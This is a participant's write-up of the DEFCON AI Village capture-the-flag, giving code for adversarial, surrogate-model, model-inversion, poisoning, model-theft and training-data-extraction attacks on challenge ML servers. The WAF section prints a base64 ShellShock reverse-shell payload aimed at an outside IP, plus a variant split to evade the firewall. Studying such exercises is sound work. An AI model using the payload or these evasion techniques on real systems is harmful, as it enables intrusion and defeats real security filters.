

**Note**: I pieced together this notebook after the servers were taken down, so I wasn't able to actually obtain the flags. The solutions should yield the correct results though.
CTF Template

Welcome to the DEFCON AI Village Capture-the-Flag (CTF). Feel free to copy this notebook and use it as the foundation for your submissions.
Intro

Help Henry Hacker get to Homecoming! In this series of challenges, you'll be interacting with various machine learning challenges. You're welcome to use this notebook as a template, but can also use any other resources. Submission Helper code is just there to show you how to interact with a challenge. You're encouraged to write your own code. There are no fake flags, so if you're returned a 256 character-long string, you found it! Collect those flags, add them next to their corresponding challenge in solution.csv (provided) and submit them to the scoreboard. We've provided an add_flag() function to help with this. There's no limit to how many times you try the challenges, but you can only submit solution.csv to the scoreboard 50 times per day.

CTF's are inherently puzzles that are intended to challenge you and help you learn new things. Sometimes they may be a little ambiguous or misleading. That's part of the challenge! However, if you feel like a challenge or piece of infrastructure isn't working correctly, contact the organizers through the Kaggle discussion board or the discord channel.

# We're just importing some stuff to make sure the challenges and helper code works.
# Feel free to import anything else you need (or solve in a different language), but if you overwrite these, provided code may not work.

import pandas as pd
import numpy as np
import os
import requests
from IPython.display import Image as Ima
from IPython.display import clear_output, display
from PIL import Image as Im
from torch.utils.data import Dataset, DataLoader
import torch
import joblib
import matplotlib.pyplot as plt
import json
import base64
import shutil
import warnings
from sklearn.cluster import KMeans
from sklearn.decomposition import PCA
import torchvision.transforms.functional as TF
import torchvision
from torch.utils.data import Dataset
import torchvision.transforms as T
from torchvision import datasets, transforms
import torch.nn as nn
import torch.nn.functional as F
import torch.optim as optim
from scipy import fftpack

import tensorflow as tf
from sklearn.linear_model import LogisticRegression

warnings.filterwarnings("ignore")


dir_name = "/kaggle/input/ai-village-ctf"

# Input data files are available in the read-only "../input/" directory
# You can write up to 20GB to the current directory (/kaggle/working/) that gets preserved as output when you create a version using "Save & Run All" 
# You can also write temporary files to /kaggle/temp/, but they won't be saved outside of the current session

# A helper function for tracking flags. You could do it yourself, but why?

def add_flag(challenge_id: str, flag: str) -> str:
    try:
        submission_path = "/kaggle/working/submission.csv"
        template_path = f"{dir_name}/submission.csv"
        if not os.path.isfile(submission_path) :
            shutil.copyfile(template_path, submission_path)
        flags = pd.read_csv(submission_path, index_col="challenge_id")
        valid = flags.index.to_list()
        if challenge_id in valid:
            flags.at[challenge_id] = flag
            flags.to_csv(submission_path)
            print("Flag saved. If you want to update the scoreboard, click 'submit' on the right. Remember that you can only update your score on the scoreboard 50 times per day")
        else:
            print("Invalid challenge_id")
    except:
        print("We had trouble saving that flag. Keep a copy of it and contact the CTF organizers.")

HOTDOG (id: hotdog) -- 200 Points
Scenario

This is Chester. He's heard of Hotdog/Not Hotdog, but really wants to be classified as a hot-dog (get it?).
Objective

Help Chester classify as a hotdog.
Solution

There are no restraints on what kind of image we can submit, so why not just submit a hotdog?

IMAGE_DIMS = (224, 224)

img = Im.open(f"../input/ctf-data/ctf-data/hotdog.png")
img = img.resize(IMAGE_DIMS)

plt.imshow(img)

# Submitting img to the server should yield the flag.

Math

This series of "Math" challenges is designed to introduce the concepts of dimensionality.

Data is often represented in a high dimensional space, but is actually several intrinsically low dimensional components that can be diagnosed. Intrinsic low-dimensionailty is incredibly important to machine learning because many ML algorithms rely on it. Medical EKG data is as single intrinsically 2 dimensional component, despite often being represented as 100 dimensions or more. The classic MNIST dataset is several components of 8-10 dimensions, depending on the digits class, despite being represented in 784 dimensions. The 4 math challenges are focused on this problem. If you need a hint, ask Sven at the Art Booth.
Math Challenge 1 (id: math_1) -- 100 Points

How many clusters are in the clusters1.npy, clusters2.npy, and clusters3.npy? The key is the number of clusters in order, with no spaces. These files are available in the input directory under math.
Solution

We can use an existing clustering algorithm to find the optimal number of clusters in each case.

# Submission Helper

one = np.load(f'{dir_name}/math/clusters1.npy')
two = np.load(f'{dir_name}/math/clusters2.npy')
three = np.load(f'{dir_name}/math/clusters3.npy')

MAX_CLUSTERS = 10

# Find number of clusters for clusters1.npy

print("Scores for clusters1.npy:")
for i in range(1, MAX_CLUSTERS):
    kmeans = KMeans(n_clusters=i, random_state=0).fit(one)
    score = kmeans.score(one)
    print(score)
    
print()

print("Scores for clusters2.npy:")
for i in range(1, MAX_CLUSTERS):
    kmeans = KMeans(n_clusters=i, random_state=0).fit(two)
    score = kmeans.score(two)
    print(score)

print()
    
print("Scores for clusters3.npy:")
for i in range(1, MAX_CLUSTERS):
    kmeans = KMeans(n_clusters=i, random_state=0).fit(three)
    score = kmeans.score(three)
    print(score)

The correct number of clusters is simply where we see the largest relative score increase. In our case, the number of clusters is 5, 2, and 3. Submitting 523 to the server should yield the flag.
Math Challenge 2 (id: math_2) -- 200 Points

What's the dimensionality of the data in first_dim1.npy, first_dim2.npy, and first_dim3.npy? The key is the number of dimensions in order, with no spaces. These files are available in the input directory under math.
Solution

We can use PCA decomposition here.

# Submission Helper

one = np.load(f'{dir_name}/math/first_dim1.npy')
two = np.load(f'{dir_name}/math/first_dim2.npy')
three = np.load(f'{dir_name}/math/first_dim3.npy')

print("Scores for one: ")
for i in range(1, 8):
    pca = PCA(n_components=i)
    pca.fit(one)

    score = pca.score(one)
    print(score)
    
print("\nScores for two: ")
for i in range(1, 8):
    pca = PCA(n_components=i)
    pca.fit(two)

    score = pca.score(two)
    print(score)

print("\nScores for three: ")
for i in range(1, 8):
    pca = PCA(n_components=i)
    pca.fit(three)

    score = pca.score(three)
    print(score)

Similarly to Math1, we can tell from these scores that the solution should be 354.
Math Challenge 3 (id: math_3) -- 300 Points

What's the dimensionality of the data in second_dim1.npy, second_dim2.npy, and second_dim3.npy? The key is the number of the dimensionality in order, with no spaces. These files are available in the input directory under math.
Solution

Essentially the same process as for Math2

# Submission Helper

one = np.load(f'{dir_name}/math/second_dim1.npy')
two = np.load(f'{dir_name}/math/second_dim2.npy')
three = np.load(f'{dir_name}/math/second_dim3.npy')

print("Scores for one: ")
for i in range(1, 8):
    pca = PCA(n_components=i)
    pca.fit(one)

    score = pca.score(one)
    print(score)
    
print("\nScores for two: ")
for i in range(1, 8):
    pca = PCA(n_components=i)
    pca.fit(two)

    score = pca.score(two)
    print(score)

print("\nScores for three: ")
for i in range(1, 8):
    pca = PCA(n_components=i)
    pca.fit(three)

    score = pca.score(three)
    print(score)

Just like in Math2, these scores tell us the solution is 474.
Math Challenge 4 (id: math_4) -- 400 Points

What's the dimensionality of the clusters in clusters1.npy? The key is the dimensions ordered by cluster size (smallest to largest), with no spaces. These files are available in the input directory under math.

NUM_CLUSTERS = 5

one = np.load(f'{dir_name}/math/clusters1.npy')
kmeans = KMeans(n_clusters=NUM_CLUSTERS, random_state=0).fit(one)

sizes = [0] * NUM_CLUSTERS

pred = kmeans.predict(one)

for i in range(NUM_CLUSTERS):
    sizes[i] += list(pred).count(i)

print(sizes)

for i in range(5):
    print(f'Cluster {i}: ')
    cluster = np.array([x for k, x in enumerate(one) if pred[k] == i])
    print(f'Cluster size: {len(cluster)}')
    
    for j in range(6):
        try:
            pca = PCA(n_components=j)
            pca.fit(cluster)
        
            score = pca.score(cluster)
        except:
            score = float('-inf')
            
        print(score)
        
    print('\n')

This took a bit more work than the previous math problems, but the idea remains the same. The above values tell us the solution is 54312.<\p>
WIFI (id: wifi) -- 200 Points
Scenario

You really need to check your email, unfortunately you don't know the password. Fortunately, someone wrote it down. Unfortunately, it's written down on a low-dimensional manifold embedded in a very high-dimensional space. Check out the wifi/Embedded characters.npz file -- a list of tokens is given in the tokens key with their corresponding embeddings in the same order under the embeddings key -- and recover the password.
Objective

The password is your flag, like all others, it has the format FLAG{something}
Solution

This was a beautiful problem, and tricky! The trick is to realize that we can project the embeddings down to a 2-dimensional space using PCA, which enables us to visualize them. When we do this, we get the following.

x = np.load(f'{dir_name}/wifi/Embedded_characters.npz')
embed = x['embeddings']

pca = PCA(n_components=2)
pca.fit(embed)

x = []
y = []

for idx in range(len(embed)):
    x.append(pca.transform(embed)[idx, 0])
    y.append(pca.transform(embed)[idx, 1])

plt.scatter(x, y)

This is very clearly not a coincidence that the embeddings produce this shape. Indeed, if we start from the interior of the spiral and make our way outwards, the embeddings spell out 'FLAG{TURNED}'. My code for doing this essentially involved trying out all the embeddings and matching them to the diagram to get the correct order, which was quite tedious and I won't include it here. I'm sure there's a more elegant way to code it up though.
HOTTERDOG (id: hotterdog) -- 400 Points
Scenario

Chester submitted himself in the "most creative hotdog" contest. They use machine vision to score the hotdogs, but oh no he already submitted his headshot.
Objective

Help Chester classify as a hotdog, but it has to look like Chester to a human. Modify his picture to fool a classifier.
Solution

This was a pain. Mostly because I hadn't done Theft and Salt yet. If you have access to the full model weights, then you can perform what's known as a white-box adversarial attack to fool the classifier, which is exactly what we did for theft and salt. However, I didn't know what model was being used by the server, so I had to resort to a black-box adversarial attack, which in general is much more difficult.

My solution is based on the algorithm described in this paper, which is known as a Boundary Attack. The intuition behind this technique is to start with an image that is classified as a hotdog (adversarial), then perform a random walk along the boundary between the adversarial and non-adversarial regions. This needs to be performed carefully, as described in the paper, to remain adversarial (i.e still be classified as a hotdog) while also becoming more similar to the non-adversarial image, which in this case is the original Chester image.

The code to execute this attack is included below, and can be unreliable. I've included an example of what the image will look like after a certain number of iterations, but I had to rerun the attack multiple times before getting a sample that successfully fooled the classifier. In the end though, I was able to produce a successful adversarial image using only black-box methods, which is pretty cool.

Note: the code is based heavily on the implementation here

def is_hotdog(image):
    img = T.ToPILImage()(image.squeeze())
    img_bytes = img.tobytes()
    b64_img_bytes = base64.urlsafe_b64encode(img_bytes)

    while True:
        try:
            r = requests.post("https://hotdog.fly.dev/score", data=json.dumps({"input": b64_img_bytes.decode()}))
            
            # If len(r.text) >= 120, it means we've gotten the flag from the hotdog server,
            # so our image is classified as a hotdog.
            return len(r.text) >= 120
        except:
            pass
        
def get_diff(s1, s2):
    return np.linalg.norm(s1 - s2, axis=(1, 2))

def orthog_perturb(delta, prev, target):
    perturb = np.random.randn(1, 224, 224, 3)
    perturb /= np.linalg.norm(perturb, axis=(1, 2))
    perturb *= delta * np.mean(get_diff(target, prev))
    
    # Projection
    diff = target - prev
    diff /= get_diff(target, prev)
    
    perturb -= (np.vdot(perturb, diff) / np.linalg.norm(diff) ** 2) * diff
    
    overflow = prev + perturb
    perturb -= overflow * (overflow > 1)
    
    underflow = prev + perturb
    perturb -= underflow * (underflow < 0)
    
    return perturb

def forward_perturb(epsilon, prev, target):
    return (target - prev) * epsilon

def predict(sample):
    img = T.ToPILImage()(torch.Tensor(sample).moveaxis(3, 1).squeeze())
    img_bytes = img.tobytes()
    b64_img_bytes = base64.urlsafe_b64encode(img_bytes)
    
    while True:
        try:
            r = requests.post("https://hotdog.fly.dev/score", data=json.dumps({"input": b64_img_bytes.decode()}))

            if len(r.text) > 120:
                return 1
            else:
                return 0
        except:
            pass

def show_image(img):
    image_tensor = torch.Tensor(img).moveaxis(3, 1)
    plt.imshow(image_tensor.squeeze().permute(1, 2, 0))
    
chester = Im.open('../input/ctf-data/ctf-data/chester.png')
chester = chester.resize((224, 224))
chester = TF.to_tensor(chester)
chester = chester.unsqueeze(0)

hotdog = Im.open('../input/ctf-data/ctf-data/hotdog.png')
hotdog = hotdog.resize((224, 224))
hotdog = TF.to_tensor(hotdog)
hotdog = hotdog.unsqueeze(0)

initial_sample = torch.moveaxis(hotdog, 1, 3).numpy()
target_sample = torch.moveaxis(chester, 1, 3).numpy()

adversarial_sample = initial_sample

epsilon = 0.1
delta = 0.01

ATTACK_CLASS = 1

saved_images = []
saved_queries = []

#################################################################################################
#################################################################################################

# The following is the code to run the actual attack algorithm. Because the servers are no longer
# online, it will not run because it makes queries to the server to determine whether an image
# is adversarial or not. I've included the final image I used to obtain the flag, and was a
# direct result of running the below algorithm. There were a few small tweaks I made to the
# original starting image - I believe I rotated the hotdog to be more inline with the Chester,
# but this was simply to help the algorithm converge faster.
#
# Note - the full process took a few hours to complete, mostly because querying the flag server
# is slow.

#################################################################################################
#################################################################################################

# Move towards the boundary
# queries = 0
# while True:
#     trial_sample = adversarial_sample + forward_perturb(epsilon, adversarial_sample, target_sample)
#     prediction = predict(trial_sample)

#     queries += 1
#     if prediction == ATTACK_CLASS:
#         adversarial_sample = trial_sample
#         break
#     else:
#         epsilon *= 0.9
        
# # Run iterative attack
# for j in range(100000):
#     if j % 10 == 0:
#         print(f'Queries: {queries}')
#         print(f'MSE: {np.mean(get_diff(target_sample, adversarial_sample))}')
#         saved_images.append(adversarial_sample)
#         saved_queries.append(queries)
        
#     while True:
#         d_score = 0
#         good_sample = np.zeros(0)
        
#         for i in range(10):
#             trial_sample = adversarial_sample + orthog_perturb(delta, adversarial_sample, target_sample)
#             prediction = predict(trial_sample)
#             queries += 1
            
#             if prediction == ATTACK_CLASS:
#                 good_sample = trial_sample
#                 d_score += 0.1

#         if d_score > 0.0:
#             if d_score < 0.3:
#                 delta *= 0.9
#             elif d_score > 0.7:
#                 delta /= 0.9

#             adversarial_sample = good_sample
#             break
#         else:
#             delta *= 0.9
            
#     # Forward step
#     step = 0
#     while True:
#         step += 1
#         trial_sample = adversarial_sample + forward_perturb(epsilon, adversarial_sample, target_sample)
#         prediction = predict(trial_sample)
#         queries += 1
        
#         if prediction == ATTACK_CLASS:
#             adversarial_sample = trial_sample
#             epsilon /= 0.5
#             break
#         elif step > 500:
#             break
#         else:
#             epsilon *= 0.5

adversarial = Im.open('../input/ctf-data/ctf-data/adversarial-chester.png')
adversarial = adversarial.resize((224, 224))

# Guess it's close enough to fool the classifier!
plt.imshow(adversarial)

Honorstudent (id: honorstudent) -- 300 Points
Scenario

Look at your report card! That's an F. You won't be able to go to homecoming with that grade. Can you use some carefully placed whiteout to fool your parents into thinking it's an A?
Objective

Modify and submit your tampered f.png. Be careful to not overdo it!
Solution

Here I was able to use a white-box adversarial attack by first training a small model to classify letters, then generate an adversarial example against that surrogate model. It took a few tries, but I was finally able to get an image that fooled the classifier. The exact image that I used is shown at the end of the code.

transform = transforms.Compose([lambda img: torchvision.transforms.functional.rotate(img, -90),
                                lambda img: torchvision.transforms.functional.hflip(img),
                                transforms.ToTensor()])

dataset = datasets.EMNIST(root='./emnist_data/', split = 'letters', train=True, transform=transform, download=True)
dataloader = torch.utils.data.DataLoader(dataset, batch_size=128, shuffle=True)

class Net(nn.Module):
    def __init__(self):
        super().__init__()
        self.conv1 = nn.Conv2d(1, 32, 5, padding='same')
        self.conv2 = nn.Conv2d(32, 32, 5, padding='same')
        self.conv3 = nn.Conv2d(32, 32, 5, padding='same')
        self.conv4 = nn.Conv2d(32, 1, 5, padding='same')
        
        self.fc1 = nn.Linear(784, 256)
        self.fc2 = nn.Linear(256, 27)

    def forward(self, x):
        x = F.relu(self.conv1(x))
        x = F.relu(self.conv2(x))
        x = F.relu(self.conv3(x))
        x = F.relu(self.conv4(x))
        
        x = torch.flatten(x, 1) # flatten all dimensions except batch
        x = F.relu(self.fc1(x))
        x = self.fc2(x)

        return x

device = torch.device('cuda' if torch.cuda.is_available() else 'cpu')
net = Net().to(device)

criterion = nn.CrossEntropyLoss()
optimizer = optim.Adam(net.parameters(), lr=0.00001)

for epoch in range(10):
    running_loss = 0.0

    for k, data in enumerate(dataloader, 0):
        inputs, labels = data

        inputs = inputs.to(device)
        labels = labels.to(device)

        # zero the parameter gradients
        optimizer.zero_grad()
        
        # forward + backward + optimize
        outputs = net(inputs)
        loss = criterion(outputs, labels)

        loss.backward()
        optimizer.step()

        running_loss += loss.item()

    print(f'Epoch: {epoch + 1}, loss: {running_loss / len(dataloader):0.5f}')

image = Im.open(f'{dir_name}/honorstudent/f.png')
image = image.resize((28, 28))
x = TF.to_tensor(image)
x.unsqueeze_(0)
x = x.to(device)


EPSILON = 0.001

for i in range(1000):
    x.requires_grad = True
    output = net(x)
    target = torch.Tensor([1]).type(torch.LongTensor).to(device)
    loss = F.nll_loss(output, target)

    net.zero_grad()
    loss.backward()
    data_grad = x.grad.data
    
    with torch.no_grad():
        x -= data_grad.sign() * EPSILON
        x = torch.clamp(x, 0, 1)

# If we run the code enough times, this image should eventually be an adversarial example
img = T.ToPILImage()(x.squeeze().squeeze())
plt.imshow(img)
plt.show()

# The actual adversarial image that I used
adversarial = Im.open('../input/ctf-data/ctf-data/adversarial-a.png')

# Guess it's close enough to fool the classifier!
plt.imshow(adversarial)

Secret Sloth (id: sloth) -- 400 Points
Scenario

The sloth in secret.sloth/secret-sloth.png has a very cool hat... and a secret message for you. The message is your flag.
Objective

The flag is in the image somewhere; as always, look for FLAG{something}
Solution

This was tricky until you got the right idea. The absolute value of the fourier transform reveals the flag.

sloth = plt.imread(f'{dir_name}/secret.sloth/secret-sloth.png')
sloth_fft = fftpack.fft2(sloth)

plt.imshow(np.abs(sloth_fft))

Bad to Good (id: bad_to_good) -- 300 Points
Scenario

You can’t buy a homecoming ticket if you get classified as a “good student”. Can you help Henry poison the classifier? He can only access one of four classes grades, but he can influence the everyone in the class.
Objective

Modify and submit your tampered csv. Try and get Henry classified as a good student. Be careful to not overdo it!
Solution

I have no code for this solution because I manipulated all the values in the CSV file by hand. I only had to tweak a few values to aquire the flag. Most of my changes involved "boosting" Henry's stats and decreasing stats for students that had a good score.
Inference (id: inference) -- 400 Points
Scenario

Model model on the wall, who is the fairest of them all?

?gnidaer llits uoy era yhW .uoy htiw skcans thguorb ev'dluohs uoY .skcans rof pots t'noD .won oG .tsaf oG .niW .galf eht teG .ledom eht esreveR
Objective

Retrieve the images that spell the flag. Wrap any text in FLAG{}

If you need a hint, there's a guy named moo somewhere.
Solution

The hint was quite helpful, and my solution literally involved reversing the model by creating a neural network that accepted 6 inputs and output an input. I generated training data for the network by using queries against the server involving images from the EMINST data set. The code below won't actually run because it involves querying the server, but it is what I used to acquire the flag.

# class NetRev(nn.Module):
#     def __init__(self):
#         super().__init__()
#         self.fc1 = nn.Linear(6, 256)
#         self.fc2 = nn.Linear(256, 1024)
        
#         self.conv1 = nn.Conv2d(1, 16, 3, padding='same')
#         self.conv2 = nn.Conv2d(16, 16, 3, padding='same')
#         self.conv3 = nn.Conv2d(16, 1, 3, padding='same')
        
#     def forward(self, x):
#         x = F.relu(self.fc1(x))
#         x = F.relu(self.fc2(x))
        
#         x = x.reshape(x.shape[0], 1, 32, 32)
        
#         x = F.relu(self.conv1(x))
#         x = F.relu(self.conv2(x))
#         x = F.relu(self.conv3(x))

#         return x


# net = NetRev()
# criterion = nn.MSELoss()

# optimizer = optim.Adam(net.parameters(), lr=0.001)

# transform = torchvision.transforms.Compose([
#     lambda img: torchvision.transforms.functional.rotate(img, -90),
#     lambda img: torchvision.transforms.functional.hflip(img),
#     torchvision.transforms.Resize((32, 32)),
#     torchvision.transforms.ToTensor()
# ])

# data = datasets.EMNIST(root='./emnist_data/', split = 'letters', train=True, transform=transform, download=True)
# dataloader = DataLoader(dataset=data, batch_size=1, shuffle=True)

# # Generate a dataset by querying the server

# images = []
# outputs = []

# for k, d in enumerate(dataloader, 0):
#     x, y = d

#     x = x.to(device).float().moveaxis(1, 3)
    
#     try:
#         response = requests.post("https://inference.fly.dev/score", data = json.dumps({"input": x.tolist()}))
#         resp = json.loads(response.text)

#         images.append(x.cpu())
#         outputs.append(torch.Tensor(resp['outputs'][0]))
#     except requests.exceptions.ConnectionError:
#         continue
        
# class ImgDataset(Dataset):
#     def __init__(self, images, outputs):
#         self.images = images
#         self.outputs = outputs
      
#     def __len__(self):
#         return len(self.images)
    
#     def __getitem__(self, idx):
#         return {'data': self.images[idx], 'output': self.outputs[idx]}
    
# img_dataset = ImgDataset(images, outputs)
# img_dataloader = DataLoader(dataset=img_dataset, batch_size=32, shuffle=True)

# # Train the reversed model

# net = NetRev().to(device)
# criterion = nn.MSELoss()

# optimizer = optim.Adam(net.parameters(), lr=0.001)

# for epoch in range(1000):
#     running_loss = 0.0

#     for k, d in enumerate(img_dataloader, 0):
#         inputs, labels = d['data'].squeeze(1).moveaxis(3, 1), d['output']
        
#         inputs = torch.Tensor(inputs).to(device)
#         labels = labels.to(device)

#         # zero the parameter gradients
#         optimizer.zero_grad()

#         # forward + backward + optimize
#         preds = net(labels)

#         loss = criterion(inputs, preds)
        
#         loss.backward()
#         optimizer.step()

#         running_loss += loss.item()

#     print(f'Epoch: {epoch + 1}, loss: {running_loss / len(dataloader):0.5f}')
    
# # At this point, we can obtain the flag by passing [1, 0, 0, 0, 0, 0], [0, 1, 0, 0, 0, 0], etc. into
# # the reversed model, which outputs images that resemble the letters DEFCON. The E and the O seem
# # disformed, so I tried D3FC0N, which worked.

Baseball (id: baseball) -- 300 Points
Scenario

Henry has to miss baseball tryouts to get ready for his date. Can you cover for him? Henry is a pitcher and the team uses software to analyze pitch patterns to classify pitchers.
Objective

Throw 15 pitches at x,y (each bounded on [0,29]). Check out test_pitch.json to see the expected format. Can you throw 15 pitches to get classified as Henry?
Solution

My solution involved training a surrogate model to mimic the model from the server, then attempting to fool that surrogate model into outputting Henry. Again, since this code requires querying the server, it won't actually run, but is what I used to obtain the flag.

# class Net(nn.Module):
#     def __init__(self):
#         super().__init__()
#         self.fc1 = nn.Linear(30, 64)
#         self.fc2 = nn.Linear(64, 64)
#         self.fc3 = nn.Linear(64, 64)
#         self.fc3 = nn.Linear(64, 64)
#         self.fc4 = nn.Linear(64, 32)
#         self.fc5 = nn.Linear(32, 1)

#     def forward(self, x):
#         x = F.relu(self.fc1(x))
#         x = F.relu(self.fc2(x))
#         x = F.relu(self.fc3(x))
#         x = F.relu(self.fc4(x))
#         x = self.fc5(x)

#         return x

# device = torch.device('cuda' if torch.cuda.is_available() else 'cpu')

# net = Net().to(device)

# #criterion = nn.CrossEntropyLoss()
# criterion = nn.MSELoss()

# optimizer = optim.Adam(net.parameters(), lr=0.00001)

# def gen_rand_sequence():
#     pitches = []
#     for j in range(15):
#         x = random.randint(0, 29)
#         y = random.randint(0, 29)
        
#         pitches.append([x, y])
        
#     return pitches

# def seq_to_json(seq):
#     j = {"pitches": []}
    
#     for pitch in seq:
#         j["pitches"].append({'x': pitch[0], 'y': pitch[1]})
        
#     return j

# data = {'sarah': [], 'henry': []}

# for i in range(100000):
#     seq = gen_rand_sequence()
#     seq_json = seq_to_json(seq)
    
#     r = requests.post("https://bball.fly.dev/score", json=seq_json)
    
#     if 'sarah' in r.text:
#         data['sarah'].append(seq)
#     elif 'henry' in r.text:
#         data['henry'].append(seq)
        
# class SeqDataset(Dataset):
#     def __init__(self, sarah_seq, henry_seq):
#         self.sarah = sarah_seq
#         self.henry = henry_seq
      
#     def __len__(self):
#         return len(self.sarah) + len(self.henry)
    
#     def __getitem__(self, idx):
#         if idx < len(self.sarah):
#             return {'data': self.sarah[idx], 'label': 0.0}
#         else:
#             return {'data': self.henry[idx - len(self.sarah)], 'label': 1.0}

# # Train the surrogate model
        
# sarah = torch.Tensor(data['sarah']).flatten(1, 2)
# henry = torch.Tensor(data['henry']).flatten(1, 2)

# dataset = SeqDataset(sarah, henry)
# dataloader = DataLoader(dataset=dataset, batch_size=256, shuffle=True)

# for epoch in range(150):
#     running_loss = 0.0

#     for k, d in enumerate(dataloader, 0):
#         inputs, labels = d['data'], d['label']

#         inputs = inputs / 30

#         inputs = inputs.to(device).float()
#         labels = labels.to(device).float().unsqueeze(1)

#         # zero the parameter gradients
#         optimizer.zero_grad()

#         # forward + backward + optimize
#         outputs = net(inputs)

#         loss = criterion(outputs, labels)
#         loss.backward()
#         optimizer.step()

#         running_loss += loss.item()

#     print(f'Epoch: {epoch + 1}, loss: {running_loss / len(dataloader):0.5f}')
    
# def seq_to_tensor(seq):
#     return torch.unsqueeze(torch.Tensor(seq).flatten(), dim=0)

# def tensor_to_seq(tensor):
#     seq = []
#     tensor = tensor.squeeze()
    
#     for i in range(0, 30, 2):
#         seq.append([math.floor(tensor[i].item() * 30), math.floor(tensor[i + 1].item() * 30)])
        
#     return seq

# # Run a bunch of iterations attempting to fool the surrogate model. Eventually, this outputted Henry and
# # gave me the flag.

# for i in range(1000000):
#     EPSILON = random.random() * 0.03
#     NUM_ITERS = random.randint(50, 800)
    
#     x = seq_to_tensor(gen_rand_sequence()).to(device) / 30

#     for j in range(NUM_ITERS):
#         x.requires_grad = True

#         output = net(x)

#         target = torch.Tensor([1]).type(torch.FloatTensor).to(device).unsqueeze(1)

#         loss = F.mse_loss(output, target)

#         net.zero_grad()
#         loss.backward()
#         data_grad = x.grad.data

#         with torch.no_grad():
#             x -= data_grad.sign() * EPSILON
#             x = torch.clamp(x, 0, 0.9999)

#     j = seq_to_json(tensor_to_seq(x))
    
#     r = requests.post("https://bball.fly.dev/score", json=j)
    
#     if "Not 15 unique pitches" in r.text:
#         continue
        
#     print(r.text)
#     print()
    
#     if "Bring the heat!" in r.text:
#         print(tensor_to_seq(x))
#         break

WAF (id: waf) -- 500 Points
Scenario

A ML model has been built to detect a 0-day. This model is used by a Web Application Firewall to block malicious requests.
Objective

The goal of the challenge is to discover what the 0-day is by what it is blocking, and then bypass the WAF to exploit the system.

PS: The WAF assesses malicious strings in 5 characters blocks.
Solution

The key for me here was recognizing that YmFzaC is the base64 encoding for the word "bash", which strongly indicates that we should be sending a malicious bash script. If you append/prepend random characters to YmFzaC, evenutally you'll get fragments of a longer message, each of which are rejected by the WAF. If you expand this out, you'll eventually get something like

KCkgeyA6O307IC9iaW4vYmFzaCAtaSA+JiAvZGV2L3RjcC8yMjcuMjI3LjIyNy4yMjcvNDIwMCAwPiYx

which is the base64 encoding for the ShellShock exploit. Inserting '=' characters to bypass the WAF, the following payload should return the flag.

KCkg=eyA6=O307=IC9i=aW4v=YmFz=aCAt=aSA+=JiAv=ZGV2=L3Rj=cC8y=Mjcu=MjI3=LjIy=Ny4y=Mjcv=NDIw=MCAw=PiYx
Excuse me, your training data is leaking (id: leakage) -- 200 Points
Scenario

While digging around a poorly secured S3 bucket, you found an old version of a pretrained char-RNN model (leakage/pretrained_model.pt). The scripts in the same bucket suggest that -- in addition to doorstop Russian literature -- it was accidentally trained on a whole load of system files, including an unencrypted password file! Those files aren't around anymore, but you've got the model weights, and you've found an old myspace login: "xXx_SkynetKilla_xXx" (they were 13 at the time, and would rather forget the whole thing, thank you very much). Can you recover their password?

The following code should allow you to load the model and featurize a string for use in the model.

import torch
from torch import nn
from torch.nn import functional as F

class LM(nn.Module):
    def __init__(self):
        super(LM, self).__init__()
        self.E = nn.Embedding(256, 32)
        self.LSTM = nn.LSTM(32,128, 2, batch_first=True, dropout=.1)
        self.predict = nn.Sequential(
            nn.Linear(128, 128),
            nn.LayerNorm(128),
            nn.ELU(),
            nn.Linear(128, 256)
        )
    def forward(self, x):
        h = self.E(x)
        h = self.LSTM(h)[0][:,-1,:]
        h = self.predict(h)
        return h

def featurize(s):
    return torch.Tensor([[int(ord(x)) for x in s]]).long()

model = LM()
model.load_state_dict(torch.load("pretrained_model.pt"))

Objective

The password is your flag, as usual it is in the format FLAG{something}
Solution

This was pretty straightforward if you're familiar with how recurrent neural networks work. By continuously predicting the next character starting from the input xXx_SkynetKilla_xXx and appending the resulting character, you'll eventually acquire the flag as shown below.

import torch
from torch import nn
from torch.nn import functional as F

class LM(nn.Module):
    def __init__(self):
        super(LM, self).__init__()
        self.E = nn.Embedding(256, 32)
        self.LSTM = nn.LSTM(32,128, 2, batch_first=True, dropout=.1)
        self.predict = nn.Sequential(
            nn.Linear(128, 128),
            nn.LayerNorm(128),
            nn.ELU(),
            nn.Linear(128, 256)
        )
    def forward(self, x):
        h = self.E(x)
        h = self.LSTM(h)[0][:,-1,:]
        h = self.predict(h)
        return h

def featurize(s):
    return torch.Tensor([[int(ord(x)) for x in s]]).long()

model = LM()
model.load_state_dict(torch.load(f"{dir_name}/leakage/pretrained_model.pt"))

in_data = "xXx_SkynetKilla_xXx"
password = ''
for i in range(22):
    output = model(featurize(in_data))
    
    letter = chr(torch.topk(output.flatten(), 1).indices[0])
    password += letter
    
    in_data = in_data[1:] + letter
    
print(password)

FORENSICS (id: forensics) -- 300 Points
Scenario

ML Models have a lot of information stored within them that you might not realise is useful, such as the Model architecture and model name. For this challenge, we've swapped out the model name with the flag in the attached file.
Objective

Retreive the flag from the attached file (defcon-ai-village-ctf/forensics/forensics.h5). Try to do it by viewing the model in keras rather than just looking through the file :) PS, replace the () characters with {} in the flag submission.
Solution

Gotta admit, I totally just searched the file :). The flag was F0R3NS1C5_XD.
THEFT (id: theft) -- 100 Points
Scenario

A client has spun up a website to identify images, is there a way to steal their machine learning model and use the knowledge within it to backdoor this photo of an owl to be a turtle (loggerhead).
Objective

The goal of this challenge is to steal the model to do an offline evasion attack against it. A useful resource to get started is: https://tcode2k16.github.io/blog/posts/picoctf-2018-writeup/general-skills/#solution-20
Solution

This problem was pretty straightforward if you didn't fall into the trap of trying to decode the encpickle file, which turned out to be a red herring. The model being used by the server is the pre-trained MobileNet model, which we can access fully in Keras. This allows us to use the white box adversarial attack described in the above link. My code uses slightly different syntax for computing the gradients, but the approach is the same.

model = tf.keras.applications.MobileNetV2(
    input_shape=None,
    alpha=1.0,
    include_top=True,
    weights="imagenet",
    input_tensor=None,
    pooling=None,
    classes=1000,
    classifier_activation="softmax",
)

model.trainable = False

# ImageNet labels
decode_predictions = tf.keras.applications.mobilenet_v2.decode_predictions

def preprocess(image):
    image = tf.cast(image, tf.float32)
    image = tf.image.resize(image, (224, 224))
    image = tf.keras.applications.mobilenet_v2.preprocess_input(image)
    image = image[None, ...]
    return image

def get_imagenet_label(probs):
    return decode_predictions(probs, top=1)[0][0]

owl = Im.open(f'{dir_name}/theft/owl.jpg')
owl = preprocess(owl)

for i in range(100):
    with tf.GradientTape() as tape:
        tape.watch(owl)
        
        pred = model(owl)
        
        loss = (pred[0, 33] - 1) ** 2
        
    gradient = tape.gradient(loss, owl)
    owl = owl - 0.01 * tf.sign(gradient)
        
